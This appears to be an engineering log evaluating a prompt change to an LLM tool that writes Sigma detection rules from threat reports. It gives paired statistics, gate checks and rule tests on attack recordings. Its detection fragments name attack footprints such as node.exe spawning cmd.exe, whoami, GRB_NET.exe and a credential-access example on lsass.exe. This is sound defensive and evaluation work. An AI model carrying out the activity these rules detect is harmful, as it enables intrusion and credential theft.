- **Mechanism (primary):** per case, of the path items a final rule uses (kept or cut), the share kept. Paired over
  the cases where both versions use at least one path item; mean difference B − A, bootstrap 95% CI (10,000
  resamples, seed 0). **It must be entirely above 0,** and is read beside the no-change spread.
  - Reported with it: the pooled counts (kept, cut, in no rule) per version; cases with at least one cut path,
    paired exact McNemar.
  - Guard against using fewer paths: cases with at least one path kept must not be fewer in B at McNemar p < 0.05.
- **Outcome (secondary, reported, not required):** of the expert values the reports hold (the hand-off measure's
  unit 1), those in a final rule, paired by value, exact McNemar, as in Change 62. Read beside the same-code
  spread (CH7 67).
- **No harm (gate), as in the last sessions:**
  - S3u and S5u: `compare_arms.py`; harm = B lower with its 95% CI entirely below 0.
  - S1 and S1r: paired exact McNemar; harm = B lower at p < 0.05.
  - Cases with a parent-process rule: not lower at exact McNemar p < 0.05.
  - B has no more refused prompts or failed calls than A.
  - A failed gate is rerun once before it counts as harm.
- **Watched, reported with the result:** rules per case; rule health's share of rule values in the report and
  fields SigmaHQ never uses; S5v precision; rules that hold placeholder text from the skeleton (expected 0).
- **Keep Change 64 if** the primary is met and the gate holds. Otherwise it is not merged and the user decides.
- **After the run `[DEMO]`:** React2Shell, Grixba and ActiveMQ through B, their rules on the recordings. A longer
  path is more specific and can also miss an attack run from another folder, so the catches are reported.

**Steps, after the user's OK:**
1. The measure on `main` and its first readings (no Spark).
2. The build on its own branch and checkout (tests first; the prompt tests change only where the three parts
   are).
3. **Live check:** the two tuning cases with the most cut paths in the last run (`ad7085ac`, `05164d17`). Both
   CITABLE; every rule parses and runs; no placeholder text in any rule; kept and cut paths reported as anecdotes.
4. **The session:** A = `main`, B = A + Change 64, on the 86 gate cases (tuning 42 + confirmation set 2 44, the
   latter read as numbers only), interleaved one case at a time, one request at a time, web search off. Started
   detached once the Spark is free.
   - `[UNMEASURED]` Length: about 8.5 hours at last night's pace (45 cases, two versions, 4 h 29 min).
5. The reading, the log, the chapter notes, the user's decision.

**Not in this change** (open, each a candidate for its own change):
- The 22 of the 31 lost expert values that are not cut paths: 7 are paths in no rule, 15 are other strings. On the
  same run, 141 items are left out with no reason, and some reasons are wrong (an item "not logged in
  `file_event`" whose own line names `file_event`). A check of the writer's account in code, asked again once, is
  the next candidate.
- CH7 69 (a rule that fails validation delivered first); Change 63 (guessed program names); the search per
  footprint step (audit D7); the instructions placed after the retrieved context; the temperatures.

## 2026-11-14 — Change 64, step 1: the measure built (`eval/path_use.py`), with one amendment to its definition made before the build and before any reading (the user: "Yes, build it")

**The amendment (to the plan above, `9ac3080`): a path item may also begin with a registry hive name.**
- The plan's definition let a path item begin with a drive letter and `:\`, with `\`, with `/` or with `%`. A
  registry path as a report writes it (`HKLM\SOFTWARE\…`, `HKCU\Software\…`) begins with none of these, so the
  measure would have left out the registry paths that instruction 3's new part is about.
- **Now:** it may also begin with one of Windows' registry root keys or their short names (`HKEY_LOCAL_MACHINE`,
  `HKEY_CURRENT_USER`, `HKEY_USERS`, `HKEY_CLASSES_ROOT`, `HKEY_CURRENT_CONFIG`, `HKLM`, `HKCU`, `HKU`, `HKCR`,
  `HKCC`) followed by `\`. Nothing else in the definition changes.
- **What I had seen when I made it:** on the tuning run, a count of the evidence items by how their string begins
  (15 of 812 begin with a hive name); not their states. The ad hoc count of 115 path items in the plan had used a
  wider reading that included them. No reading with the committed measure existed.
- The instruction's wording follows: the drive letter or the hive name may be left out (final wording in the
  build's tests).

**Two limits of the measure, the same for every version `[DISCLOSE]`.**
- A file name at least half as long as its path counts as kept, because "kept" is `indicator_use`'s matching
  (`/tmp/x.sh` and a rule value `/x.sh`). So the measure undercounts cuts; it cannot invent a gain.
- As the plan says, a command line that begins with a path counts as a path item. So does a pattern that begins
  with a backslash (`\$\{.*\}`).

**Built** (tests first, offline; `tests/test_path_use.py`, 12 tests; the suite: 1,364 pass).
- One run: path items by state, the cases, the share kept per case and pooled. Two runs: the plan's paired
  comparison (`compare_runs.continuous` and `mcnemar`), "met" when the interval is entirely above 0, the guard.
- Rows without an evidence record (runs before Change 62) are counted and left out.

**The no-change pair, checked with `git diff` before any reading.**
- The tuning run (`c62pkg_B-c62.jsonl`, code `e238bf5`, 42 tuning cases) and last night's A (`c56img_A-main.jsonl`,
  code `7e11876`, 45 gate cases with images) share 24 cases, all tuning cases.
- `git diff e238bf5 7e11876 -- backend/`: one line, the pattern that reads the writer's notes into the record
  (`evidence.py`, part 0 of the repeat-penalty test). Nothing that reaches the model differs. Both ran through the
  `--code` worker with web search off.
- `git diff 7e11876 main -- backend/`: empty. So the session's A is that same pipeline.
- The older same-code pair (CH7 67) is from before Change 62 and holds no evidence record.

**Next:** the first readings with the committed tool (the tuning run; the no-change pair), logged as their own
entry.

## 2026-11-14 — Change 64, step 1: the measure's first readings (tool at `726da2e`; no model run)

**The tuning run** (`eval/path_use.py eval/results/c62pkg_B-c62.jsonl --scope windows-linux`; 42 cases, code
`e238bf5`). This replaces the ad hoc counts in the plan (115 path items: 21, 22, 72), which used a wider reading.
- Evidence items given to the writer: 812. **Path items: 100. Kept 23, cut to the file name 21, in no rule 56.**
- Cases with a path item 26 of 42; using at least one 22; with at least one cut path 9; with at least one kept 17.
- **Of the path items a final rule uses, the share kept:** per case, mean 0.661 over 22 cases; pooled 0.523
  (23 of 44).
- The two cases with the most cut paths are the plan's live-check cases: `05164d17` (5 cut, 0 kept) and `ad7085ac`
  (4 cut, 2 kept).

**The no-change spread** (`eval/path_use.py c62pkg_B-c62.jsonl c56img_A-main.jsonl --scope windows-linux`; one
pipeline run twice, three days apart; 24 cases in both, all tuning cases).
- Share kept, the 16 cases where both runs use a path item: 0.646 and 0.523; **difference −0.123, 95% CI
  [−0.333, +0.069]**; 3 cases higher, 5 lower, 8 the same.
- Pooled over the 24: kept 18, cut 15, in no rule 40; and kept 13, cut 17, in no rule 40.
- Cases with at least one cut path: 7 and 9 of 24 (only the first 2, only the second 4; McNemar p = 0.688). With at
  least one kept: 13 and 10 (4 and 1; p = 0.375).
- **Reading:** with nothing changed, the mean share moves by about a tenth on 16 cases, and its interval is about
  0.2 either side. The session's primary is read beside this. `[UNMEASURED]` With 86 cases, about twice as many
  pairs are expected, and the interval is narrower by an amount the session will show.

**Not read:** how many of the 31 expert values given and not written are cut paths by this measure (the plan's
"9" stays ad hoc; the session's secondary is the hand-off measure itself).

**Next:** the build, on its own branch and checkout (step 2).

## 2026-11-14 — Change 64, step 2: built on its own branch (`change64-keep-paths`, `8ad2251`, checkout `../SigmaAssistant-c64`); not run, not merged

**What changed** (`git diff main -- backend/`: `backend/pipeline/prompts.py` only, 23 lines added, 23 removed; the
rule-writing prompt is 9,572 characters, 8,854 on `main`).
1. **A new instruction 3b,** after instruction 3, which is unchanged:
   > **Keep a path as the evidence gives it.** When an evidence item is a file path or a registry path, match it
   > with its folders (for a registry path, its keys), not the file name alone: the file name alone also matches
   > every legitimate file of that name. The drive letter or the registry hive name may be left out. A part the
   > report shows is different on each machine (a user name, a random name) may be left out; the rest of the path
   > stays. Cut a path to its file name only when the report says the folder varies, and say so in that rule's
   > `description`.
2. **The example is a skeleton.** The Mimikatz rule and its "Input" line are gone. In their place: a note (the
   example shows only the shape of an answer; everything in angle brackets is a placeholder, never to be copied;
   every title, field and value comes from the evidence and the taxonomy), one rule whose values are placeholders,
   and a `### Notes` line `E<number>: <why this item is in no rule>`.
   - Its path value shows folders: `'\<folder>\<folder>\<file name>'`, under a field with `|endswith`. A second
     field shows a list of values under `|contains`, as the old example did.
   - Kept as they were: the heading `### Few-shot Example`, `id: <new UUID>` (Change 30), `status: experimental`,
     the author, the date slot, the twelve keys of a rule.
   - The tags are placeholders that keep SigmaHQ's form (`attack.<tactic, its words joined with hyphens>`,
     `attack.t<number of the technique>`): Change 33 found the writer copies the example's tag form. Instruction
     11 still gives `attack.credential-access` as its example.
3. **The format note** shows `'\<folder>\<folder>\<file name>'` where it showed `'\lsass.exe'`.

**Tests** (first, offline): `tests/test_change64_keep_paths.py`, 11 tests. Three older tests changed where they
pinned the old example or the list of instruction numbers (`test_generation_example.py`, Change 33;
`test_generation_yaml_blocks.py`, Change 36; `test_change54_host_footprint.py`). On the branch 1,372 pass and 4 are
skipped (data that is not in that checkout); `main` 1,365.

**The watched count is on `main`** (`08e39ae`, before the branch was cut): `eval/path_use.py` counts the final
rules that hold one of the skeleton's 20 placeholders; a test on the branch holds the example to exactly those.
On the two saved runs it reads 0, as it must (the placeholders did not exist).

**Not done:** no model has seen this prompt. Next is the live check (step 3), then the session (step 4).

## 2026-11-14 — Change 64, step 3: the live check passes; step 4: the session's set-up, fixed before the run

**Before the live check:** `eval/preflight.py` passed (tunnel, model, context 131,072 tokens, 1,365 tests, a
two-case smoke run CITABLE). No other model was loaded on the Spark.

**The live check** (the plan's two tuning cases; B's code = `change64-keep-paths` at `8ad2251` through `--code`;
`eval/run_resilient.py -- --code ../SigmaAssistant-c64 --manifest <the two cases' manifest lines> --no-web-enrich
--arm c64_livecheck --out eval/results/c64_livecheck.jsonl`; the two lines are copied from `eval/manifest.jsonl`
and kept outside `eval/`).
- **All of the plan's conditions hold:**
  1. `summarise`: CITABLE (every gate passes; 0 failed calls).
  2. Every rule parses and runs: 10 rules, 0 that cannot run (`eval/runnable_rules.py`); S1 and S1r 2 of 2.
  3. No rule holds placeholder text (`eval/path_use.py`: 0 rules in 0 cases).
- **The paths, as anecdotes** (two cases, one run each; the writer runs at temperature 0.3):

  | Case | Tuning run (`c62pkg_B-c62`) | Live check |
  |---|---|---|
  | `ad7085ac` Sourgum | kept 2, cut 4, in no rule 2 | kept 5, cut 0, in no rule 4 |
  | `05164d17` ScreenConnect | kept 0, cut 5, in no rule 4 | kept 1, cut 4, in no rule 2 |

  - Sourgum's rules now hold the folders: `TargetFilename|startswith: 'C:\Windows\System32\IME\IMEJP\'` with
    `endswith: '\IMJPUEXP.DLL'`; the registry rules end with `\CLSID\{…}\InprocServer32`.
  - ScreenConnect's rules still cut: `Image|endswith: '\LB3.exe'`, and one list `'\agent.exe'`,
    `'\SimpleService.exe'`, `'\ta.exe'`, `'\spsrv.exe'`. Its one "kept" is the measure's known limit
    (`C:\Windows\spsrv.exe` against `\spsrv.exe`, half its length). No description says the folder varies.
  - By eye: the tactic tags are hyphenated and the technique tags lower-case in all 10 rules.
- **The wording is not changed.** The check's conditions were fixed and are met; fitting the instruction to two
  cases would be tuning on them. The session measures it as built.
- Time: 149 s and 192 s per case.

**The session** (the plan of `9ac3080`, with the amendment of `726da2e`; nothing else changes).
- **Cases:** `eval/c64/session_manifest.jsonl` (committed with this entry): the 86 gate cases, 42 tuning lines
  copied unchanged from `eval/manifest.jsonl` and 44 from `eval/manifest_confirm2.jsonl`, in case-id order, so the
  two sets are mixed through the run. `load_cases` with `--scope windows-linux` keeps all 86, in file order. The 45
  lines of last night's manifest are in it, identical.
- **Versions** (each in its own checkout, fixed at its commit for the whole run; tokenizer linked in each):
  - **A** = `main` at this entry's commit (`../SigmaAssistant-arms5/A-main`). Under `backend/` it is `7e11876`.
  - **B** = `change64-keep-paths` at `8ad2251` (`../SigmaAssistant-arms5/B-c64`). Under `backend/` it differs from
    A in `prompts.py` only (23 lines added, 23 removed).
  - **The harness:** the main checkout at this entry's commit, both versions through `--code`.
- **How:** interleaved one case at a time, rotating which version goes first; one request at a time; each through
  `eval/run_resilient.py` with `--no-web-enrich --scope windows-linux`. Started detached (`nohup caffeinate -i`)
  after checking that no other model is loaded on the Spark. The script (`../SigmaAssistant-arms5/run_session.sh`)
  is last night's with the image readings removed.
- Outputs `eval/results/c64_{A-main,B-c64}.jsonl`; log `../SigmaAssistant-arms5/session.log`.
- During the run: no branch switch in the main checkout, no edit to a file the harness imports, `data/chroma_db`
  untouched. **Nothing is read before both versions are done.**
- `[UNMEASURED]` Length: about 8.5 hours at last night's pace.

**The reading, in this order** (commands fixed now; confirmation set 2 is read as numbers only):
1. `eval/summarise.py` on each file: both must be CITABLE.
2. **Primary:** `eval/path_use.py eval/results/c64_A-main.jsonl eval/results/c64_B-c64.jsonl --scope
   windows-linux`: the share kept, paired; the interval must be entirely above 0; read beside the no-change spread
   (−0.123, CI [−0.333, +0.069] on 16 pairs). With it: the pooled counts, the cases with a cut path, the guard, the
   rules holding placeholder text.
3. **Secondary:** `eval/handoff_compare.py --a … --b … --scope windows-linux`.
4. **Gate:** `eval/compare_arms.py --a … --b …` (S3u, S5u); S1 and S1r by paired exact McNemar
   (`compare_runs.mcnemar` on `metric_value`); `eval/footprint_measures.py` (cases with a parent-process rule);
   refused prompts and failed calls from the rows. A failed gate is rerun once.
5. **Watched:** rules per case and S5v precision (`compare_arms`); `eval/rule_health.py` (values in the report,
   fields SigmaHQ never uses).

## 2026-11-14 13:32 — Change 64's session started (set-up of `1113202`)

- Checked before the start: no other model loaded on the Spark. Started detached (`nohup caffeinate -i
  ../SigmaAssistant-arms5/run_session.sh`).
- The script's first line: harness `1113202`; A `1113202`; B `8ad2251`. Both checkouts clean, tokenizer linked;
  `git diff 1113202 8ad2251 -- backend/` is `prompts.py` only; `git diff 7e11876 1113202 -- backend/` is empty.
- The first case went through both versions with no error (57 s and 76 s); the rows record their code and web
  search off. The second case started with B first, as the rotation should.
- Read from the rows so far: their count, errors, time and recorded code. No rule, score or measure.
- If it stops: the same command again resumes it; finished cases are kept and skipped.

## 2026-11-14 (night) — Change 64's session: the result (plan `9ac3080`, amendment `726da2e`, set-up `1113202`) — the primary is not met; every gate holds

**The run:** started 13:32:11, finished 22:06:48 EST (8 h 35 min); 86 of 86 cases in each version; 0 failed calls,
0 relaunches; web search off (`web_enrich` false in every row). `summarise`: **both versions CITABLE** (all 7 gates
pass). Rows `eval/results/c64_{A-main,B-c64}.jsonl` (local, not committed). No code changed during the run.
- Read in the order fixed in `1113202`. One departure, of no consequence: the secondary's command took over two
  minutes, so the gate's commands were started while it ran. The primary was read before both.

**Primary (`eval/path_use.py`): not met.**
- Share of the used path items kept, paired over the 34 cases where both versions use a path item: A 0.684,
  B 0.740; **B − A +0.056, 95% CI [−0.083, +0.201]**; higher in 7 cases, lower in 6, the same in 21. The interval
  is not entirely above 0.
- Beside the no-change spread (−0.123, CI [−0.333, +0.069] on 16 pairs): +0.056 is within what the same code gives
  twice.
- Pooled: A 145 path items: kept 51, cut to the file name 25, in no rule 69. B 190: kept 56, cut 23, in no rule 111.
  - Each run alone: cases with a path item 48 and 48; using at least one 39 and 41; per-case mean share 0.665 (39
    cases) and 0.716 (41); pooled share 0.671 (51 of 76) and 0.709 (56 of 79).
- Cases with at least one cut path: A 17, B 14 of 86 (only A 9, only B 6; exact McNemar p = 0.607).
- Guard: cases with at least one kept path A 29, B 32 (only A 6, only B 9; p = 0.607). Holds.
- Final rules holding the skeleton's placeholder text: 0 in both versions (expected 0).
- **B's writer still cuts 23 paths with instruction 3b in its prompt.**
- `[DISCLOSE]` B's writer was given 45 more path items than A's (190 against 145; evidence items 1,889 against
  1,959), and has 42 more in no rule. Change 64 does not touch how the evidence list is built, so I read that as
  the earlier stages' run-to-run variation (CH7 67); not checked case by case. The primary is a share of the items
  used, which the number given does not enter.

**Secondary (`eval/handoff_compare.py`), reported, not required: no effect shown.**
- Expert values the reports hold: 258, all paired. In a final rule: A 98, B 135 (only A 16, only B 53; exact
  McNemar p < 0.0001).
- Per case (55 cases with values): more in B 11, fewer 11, the same 33; exact sign test p = 1.000.
- The two disagree because values cluster by case, which the value test does not allow for (the tool's own caveat,
  fixed with Change 62). The per-case reading is the one that stands.
- Given, not written: A 78, B 61. Given as an indicator: A 77 (37 of them in a final rule), B 116 (69).
- **Post-hoc** (an ad hoc script on the tool's functions, not committed; confirmation set 2 as numbers only):
  - The 53 values only in B's rules: 40 are in three cases. `58d8341a` 4 → 24 of 59 and `6c76b3d0` 3 → 15 of 21
    (both confirmation set 2); `ad7085ac` 1 → 9 of 9 (tuning; Sourgum, a live-check case).
  - Without the first two (the tool's `--without`): A 91, B 96 of 178 (only A 16, only B 21; p = 0.511). Without
    all three: A 90, B 87 of 169 (p = 0.711).
  - `58d8341a`: 17 of its 20 were not given to A's writer at all (A's writer was given 40 items, B's 66). That is
    a difference before the writer, which this change cannot cause. None of the 20 is a path.
  - `6c76b3d0`: 11 of its 12 were given to A's writer and not written. None is a path.
  - `ad7085ac`: all 8 are paths (`c:\windows\system32\ime\…`); 6 were given to A's writer and not written, 2 not
    given. **This is the one case where the gain is the mechanism the change is for.** It is also the case the
    plan's examples and the live check came from.
  - Over the run: 10 of the 53 values only in B are paths by the measure's definition (8 of them Sourgum's); 22 of
    the 53 were not given to A's writer.

**No-harm gate: every measure passes, so no rerun.**
- **S3u:** A 0.453, B 0.442; −0.012, 95% CI [−0.081, +0.058] (`compare_arms.py`, n = 86).
- **S5u:** A 0.298, B 0.326; +0.028, CI [−0.031, +0.089] (n = 85).
- **S1 and S1r:** 86 of 86 in both versions; no discordant case (exact McNemar p = 1; `compare_runs.mcnemar` on
  `metric_value`).
- **Cases with a parent-process rule** (`footprint_measures.py`, M2): A 29, B 30 (only A 11, only B 12; p = 1.000).
- **Refused prompts and failed calls:** A 1 and 0 of 466 calls; B 1 and 0 of 451.

**Watched.**
- Rules per case: A 5.058, B 5.140; +0.081, CI [−1.000, +1.081]. 435 and 442 rules.
- S5v as the user gets it (the F1 `compare_arms` prints; the plan's word "precision" was loose): A 0.096, B 0.119;
  +0.022, CI [−0.013, +0.060] (n = 86).
- `rule_health.py`:
  - rule values of 6+ characters that the report holds: all rules A 946 of 1,304 (0.73), B 926 of 1,258 (0.74);
    first rules A 170 of 233 (0.73), B 124 of 189 (0.66);
  - a field SigmaHQ never uses with the log source: A 21 of 435 rules, B 18 of 439; first rules 7 and 9 of 86;
  - rules that run: A 433 of 435, B 442 of 442; a log source SigmaHQ does not use: A 0, B 3 rules (no first rule).

**Seen in the same outputs, not in the plan** (descriptive; nothing claimed):
- **ATT&CK tag warnings on first rules:** A 2 warnings in 2 first rules, B 11 in 6, all `InvalidATTACKTagIssue`
  (`summarise` S2 0.02 and 0.13 issues a rule; the types counted post-hoc from the rows' `scores.validity`). S4 is
  defined on 60 cases in A and 54 in B. The old example showed real tags (`attack.credential-access`,
  `attack.t1003.001`); the skeleton describes their form in words.
- **First rules' level:** A high 84, critical 2; B high 79, medium 7 (`rule_health`). The old example's level was
  `high`; the skeleton lists the five levels.
- First rules with a parent-process field: A 12, B 19 of 86; over all rules 41 and 42 (by case, M2 above: 29, 30).
- Rules that treat a module as a program: A 2 rules in 2 cases, B 8 in 2 cases (`footprint_measures`).
- Answers cut at the limit: A 2 calls in 2 cases, B 4 in 4 (`summarise`).
- Regenerated: A 38 of 86 cases, B 29; cases ending with coverage warnings 57 and 62.
- Seconds per case 160.1 and 167.6 (+7.5, CI [−13.0, +25.8]); tokens +108 a case (CI [−2,945, +3,068]).

**Post-hoc: the writer's account of the items it leaves out** (`handoff_compare.evidence_record` on each version;
per case with `compare_runs.continuous`; an ad hoc script, not committed; not a planned measure).
- Items given 1,959 (A) and 1,889 (B). In a final rule 924 and 954. Left out with a reason in the Notes 560 and
  713. **In no rule and with no reason: 475 and 222;** cases with such an item 53 and 41.
- Per case, the share of items in no rule and with no reason (81 cases): A 0.213, B 0.127; −0.087, 95% CI
  [−0.146, −0.028]; lower in B in 43 cases, higher in 19, the same in 19.
  - The same on the no-change pair (24 cases): 0.172 and 0.197; +0.025, CI [−0.114, +0.154].
- Share of items in a final rule: 0.450 and 0.454; +0.004, CI [−0.056, +0.064]. So B's writer explains more of
  what it leaves out; it does not use more.
- Whether the reasons are right is not measured (wrong reasons were seen on the tuning run, plan `9ac3080`).

**Correction to the plan (`9ac3080`) and to step 2's entry (`14e48a5`): three things changed in the prompt, not
two.**
- The plan says the skeleton "keeps" `### Notes`. Checked today in `1113202`'s prompt: the old example had no
  `### Notes` line. The heading is named only in instructions 2 and 3 and in the format note.
- The skeleton shows one (`E<number>: <why this item is in no rule>`). So the prompt changed in three ways:
  instruction 3b, the example's values, and a Notes line shown by example.
- The fall in unexplained items fits the third. The run cannot separate the three.

**Where it stands.**
- **By the plan's rule Change 64 is not merged and the user decides:** the primary is not met, and no gain in kept
  paths is claimed.
- **No harm found:** every gate passes, no rule holds placeholder text, and every rule of B runs (442 of 442).
  Replacing the Mimikatz example with a skeleton did not break the rules' form.
- **The instruction worked in one case and not in general:** Sourgum's rules keep its folders in the live check
  and in the session; over the 34 paired cases the share moved +0.056 inside the no-change spread, and B still
  cuts 23 paths.
- **Costs seen, not gated:** more first rules with an invalid ATT&CK tag (2 → 6 of 86).
- **Not done:** the `[DEMO]` (React2Shell, Grixba and ActiveMQ through B, their rules on the recordings).
- The branch `change64-keep-paths` stays at `8ad2251`; `eval/path_use.py` and its tests stay on `main`.

## 2026-11-14 (night) — Change 64 `[DEMO]`, as planned after the run: React2Shell and Grixba caught by B, ActiveMQ not; Grixba is caught by a rule that cut its path

One run per report through B (`8ad2251`): a demonstration, not a rate. Nothing here changes the result above.

**The run.**
- Before it: the tunnel answered a real request and no model was loaded on the Spark (22:20). The preflight was not
  run again; the session's 172 cases had just finished on the same tunnel with 0 failed calls.
- Harness `b607244`, `qwen3-coder:30b`, web search off, one request at a time, 22:20 to 22:29.
- React2Shell (`271de298`) 4 rules, 156 s; Grixba (`af688c76`) 10 rules, 264 s; ActiveMQ (the R14 design case) 3
  rules, 91 s. Both files CITABLE; no answer cut; no rule holds placeholder text.
- Rows `eval/results/c64_demo_B-c64.jsonl` and `eval/results/c64_demo_activemq_B-c64.jsonl`; on the recordings
  `eval/results/c64_demo_recordings.jsonl` (`rules_on_recording.py`) and
  `EVTX Examples/results/c64-demo-activemq-2026-11-14.jsonl` (`attack_on_recording.py`). All local.

**React2Shell: caught.**
- Rule 3 (`ParentImage` ends in `\node.exe`, `Image` ends in `\cmd.exe`) matches the expert's event (record 67583)
  and no other event; both engines agree.
- Rule 1 looks for JavaScript source (`execSync`, `child_process`, `spawnSync`) in the command line of `node.exe`
  and matches nothing (the audit's D2 again). Rule 4 reads a web server log, which the recording does not hold.
- The evidence list of this case holds no path item, so instruction 3b had nothing to act on.
- Earlier single runs: caught by `main` on 2026-11-10, missed by the combined version on 2026-11-11.

**Grixba: caught, by a rule that did not follow instruction 3b.**
- Rule 8 (`Image|endswith: '\GRB_NET.exe'`) matches the expert's event (record 142649) and no other event; both
  engines agree. Earlier single runs missed it on 2026-11-10 and 2026-11-11.
- Path use on this case (`eval/path_use.py --list`): 22 path items; kept 1, cut to the file name 9, in no rule 12.
  The report gives `C:\Users\Public\Music\GRB_NET.exe` (item E33); the rule has the file name alone.
- **In SigmaHQ's recording the tool runs from a `Downloads` folder** (the recording's own expected-event file:
  `Image` `C:\Users\…\Downloads\GRB_NET.exe`). A rule that kept the report's folder would not have matched it.
- So this catch exists because the writer cut the path. It is the trade the plan named: a longer path is more
  specific and misses the same program run from another folder.
- `[DISCLOSE]` The recording is SigmaHQ's test run of the tool, not the intrusion; its folder is the tester's. It
  does not say how often real attackers move a tool. It does show that the report's folder is one intrusion's.
- The expert's rule names no file and no folder: it matches the tool's command-line options.

**ActiveMQ: not caught** (as on 2026-11-12, 0 of 3 generations on `main`).
- 3 rules: 1 ran, 2 not testable (the recording holds no network and no file event).
- The rule that ran asks for `ClassPathXmlApplicationContext` or `ProcessBuilder` in the command line of
  `java.exe`: strings from inside the code, which no command line holds. It matches no event.
- The experts' rule "Shell Process Spawned by Java.EXE" catches the first step (record 17660), as before.
- This time the rules name `java.exe` (the footprint's actor is "ActiveMQ service process"), not the invented
  `activemq.exe` of 2026-11-12. One run; nothing is claimed from it.
- The evidence list holds 4 items and no path item.

**What it adds for the decision.**
- Nothing for or against the measured result: two of the three cases gave the instruction no path, and in the
  third the writer did not follow it.
- One design point against keeping the folder as a rule for every path: the Grixba recording.

## 2026-11-14 (night) — Change 64 `[DEMO]`, second part planned (the user: "yes, run it"): `main` and B, three generations each on the three reports, their rules on the recordings; not run yet

**Why.** Tonight's demonstration ran only B, once per report. The user's question: B caught two of the three
attacks, so is that not a result? One run of one version cannot say whether `main` would have caught them too.
Earlier single runs of `main` both caught and missed React2Shell and Grixba (2026-11-09 to 2026-11-11).

**What is run** (fixed now, before any generation).
- **Reports:** React2Shell (`271de298`), Grixba (`af688c76`), ActiveMQ (the R14 design case,
  `eval/r14/activemq_manifest.jsonl`).
- **Versions:** A = `main` (`../SigmaAssistant-arms5/A-main` at `1113202`; `git diff 1113202 HEAD -- backend eval`
  is empty). B = `change64-keep-paths` at `8ad2251`. The harness is the main checkout at this entry's commit.
- **Three generations of each report by each version:** 18 generations, all new.
  - One manifest of the three cases (`../SigmaAssistant-arms5/demo3_manifest.jsonl`, lines copied unchanged).
  - A generation is one harness run of the three cases into its own file:
    `eval/results/c64_demo3_{A-main,B-c64}_gen{1,2,3}.jsonl`.
- **Order:** generation 1 A then B; generation 2 B then A; generation 3 A then B. One request at a time, web
  search off, started detached after checking that the Spark is free.
- Tonight's single B run (entry above) is not one of the three and stays reported apart.

**What is read** (the tools and definitions of the earlier demonstrations, unchanged).
- **React2Shell and Grixba:** `eval/rules_on_recording.py` on SigmaHQ's recordings. Caught = at least one rule of
  the generation matches an event the expert rule matches (Zircolite; Hayabusa as a cross-check).
- **ActiveMQ:** `eval/attack_on_recording.py` on the lab recording, entry process `java.exe` with `activemq` in
  its command line. Caught = a rule of level medium or higher matches a counted attack event.
- **Per report and version:** caught in how many of the 3 generations; the rule that caught, and whether its value
  is a path with folders or a file name alone; rules written and rules testable; other events matched.
- Each file must be CITABLE (`summarise`). `eval/path_use.py` on each file: paths kept and cut, placeholder text.

**What it can and cannot say.**
- 9 generations per version on 3 chosen reports: counts, no test, not a rate.
- **It can show a warning:** a report that `main` catches in most generations (2 of 3) and B does not. That would
  count against B in the user's decision.
- **It cannot show a gain:** an equal or higher count for B on three reports is not a measured effect. The
  session's result stands (primary not met; by the plan's rule not merged).
- `[UNMEASURED]` Length: about 50 minutes (tonight's single runs took 156 s, 264 s and 91 s).

## 2026-11-14 (night) — Change 64 `[DEMO]`, second part, the result (plan `8322c67`): React2Shell caught by `main` in 3 of 3 generations and by B in 2 of 3; Grixba and ActiveMQ by neither; no warning by the plan's rule, and no gain

**The run:** 2026-11-14 22:59:38 to 23:54:59 (55 min); 18 generations, one request at a time, web search off; harness
`8322c67`, A `1113202`, B `8ad2251`; no relaunch. Each of the six files is CITABLE (`summarise`). No rule holds
placeholder text. Rows `eval/results/c64_demo3_{A-main,B-c64}_gen{1,2,3}.jsonl`; on the recordings
`eval/results/c64_demo3_recordings.jsonl` and `EVTX Examples/results/c64-demo3-activemq-{A-main,B-c64}-2026-11-14.jsonl`
(all local).

**Caught, of 3 generations** (counts on three chosen reports; not a rate):

| report | A (`main`) | B (Change 64) |
|---|---|---|
| React2Shell | 3 | 2 |
| Grixba | 0 | 0 |
| ActiveMQ | 0 | 0 |

- **By the plan's rule there is no warning:** no report is caught by `main` in most generations and not by B
  (React2Shell: 3 of 3 and 2 of 3). **And no gain:** B catches nothing `main` misses.
- Tonight's single B run (entry `819ab92`), reported apart: React2Shell caught, Grixba caught, ActiveMQ not. With
  it B caught Grixba in 1 of 4 generations; `main` in 0 of 3 here.

**React2Shell** (`rules_on_recording.py`; the expert's event is record 67583).
- A: generation 1 `ParentImage` ends in `\node.exe` and `Image` in `\cmd.exe`; generation 2 `ParentImage` ends in
  `\node.exe` and the command line holds `whoami` or `$B0`; generation 3 the command line holds `whoami`, with
  nothing else. All three match the expert's event and no other; both engines agree.
- B: generation 1 `ParentImage` ends in `\node.exe` and the command line holds `whoami`; generation 2 the command
  line holds `whoami` (one of three strings). Both match the expert's event (Zircolite). Generation 3 asks for
  those strings in the command line of `node.exe` itself, and matches nothing.
- B's process rules name no product in their log source in all three generations (A's name `windows` in all
  three), so Hayabusa could not convert them and the cross-check is missing for B's two catches. Over the session's
  86 cases this is not a difference: rules with no product A 23 in 11 cases, B 30 in 10 cases (post-hoc count).
- A rule that is not readable YAML was delivered in A's generations 2 and 3 and B's generation 1 (CH7 69 again).
- No path item in this report's evidence in any generation.

**Grixba** (the expert's event is `GRB_NET.exe` started by `cmd.exe`, record 142649).
- A names the tool in one generation of three (`\GT_NET.exe`, the report's other file name) and never names
  `GRB_NET.exe`.
- B names `\GT_NET.exe` in all three generations and `GRB_NET.exe` in generation 3.
- **B's generation 3 kept the paths and missed.** Path use on that generation: 22 path items, kept 21, cut 1 (A's
  three generations: kept 0; B's generations 1 and 2: kept 0, cut 1 and 11). Its rule 5 asks for `Image` ending in
  `\GRB_NET.exe` **and** the command line holding `C:\Users\Public\Music`. The recording runs `GRB_NET.exe` from a
  `Downloads` folder with a command line that names no folder, so the rule misses the very program it names.
- **Tonight's single B run cut the path and caught** (`Image|endswith: '\GRB_NET.exe'` alone).
- So on this report the instruction, when followed, turned a catch into a miss. Two generations of one report: an
  illustration of the trade the plan named, not a rate.
- `[DISCLOSE]` As before: the recording is SigmaHQ's test run of the tool, not the intrusion. In B's rule the
  folder is also in a field that need not hold it (the command line), which the measure still counts as kept.

**ActiveMQ** (`attack_on_recording.py`): 0 of 3 for both, as on 2026-11-12. In every generation 1 of 3 rules is
testable, and it matches no event. The experts' rule catches the first step (record 17660).

**What it adds to the decision.**
- B is not worse than `main` on these recordings by the rule fixed before the run, and not better.
- It adds one concrete case against instruction 3b as written: keeping the report's folder made a rule miss the
  tool it names. Change 64's result stands: primary not met; by the plan's rule not merged; the user decides.

## 2026-11-15 — Change 64 kept unmerged (the user: "Keep it unmerged")

**The decision,** by the rule fixed in the plan (`9ac3080`: keep if the primary is met and the gate holds;
otherwise not merged and the user decides), the user accepting the recommendation given with the results:
